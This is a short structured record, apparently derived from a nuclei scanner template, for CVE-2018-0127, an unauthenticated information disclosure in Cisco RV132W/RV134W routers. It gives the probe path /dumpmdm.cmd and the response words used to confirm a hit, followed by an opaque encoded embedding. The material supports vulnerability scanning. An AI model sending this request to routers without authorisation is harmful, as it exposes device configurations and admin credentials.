# Slot: 2bb4e6dd7e291efa
## Domain
security/nuclei/critical

## Invariant
Cisco RV132W/RV134W Router - Information Disclosure

## Context
tags: cve, cve2018, cisco, router, vkev, vuln
cwe: CWE-306, CWE-200
provenance: nuclei-templates/http/cves/2018/CVE-2018-0127.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/dumpmdm.cmd']

## Gate
- word part=body values=['Dump', 'MDM', 'cisco', 'admin'] cond=and
- status part=body values=[200] cond=or

## Embedding
BeUBAx3u/hnqFfzrEP0DD/MHDwEo/RX0ARcE9vzLCO8EARP78wEK/PX4/gf8BQcAHfcR+PwHCespD/wIEBS5EfoF7t7m+vP0/ggBCQYCBvjxDQz+Af4JFhrz9PQRBtL2IOr5fPH56Qcw+ADu7/wQBgnxCP0SEgMF//IaCfz9HB7+HfgLHwr7BAz4EvUA/vro+xrlGATvDBro9vIICQQEEATu/DUDvfIWCens+w3sAAgBFusO4O7zGvsY4vsNBuP52w8M/+32COUnBwoSxPTw4QcU+vsA/ej+4iYOEPQV6oH5+Qv5/gIF8QQKLObW+Rgi5NUhCfcB9hQHNu8E4gcLAPEV9/UWAwD4EPfkD/n5BwIBAB0NDCLuBPH9BwMP/fAhD+z5IfvnFvUICv3j+vH4DPIT//QO8gAYAwH6DuQV+Yr3CBb68Rfw2QT/FvgCDyMw3/4F+/MzFfD15hsF9+jqFg0TBPbzE/H5APb+Fe4N5Rj2DvbrER8OAd/uBQsEBw73

## Metadata
- source: marked
- severity: critical
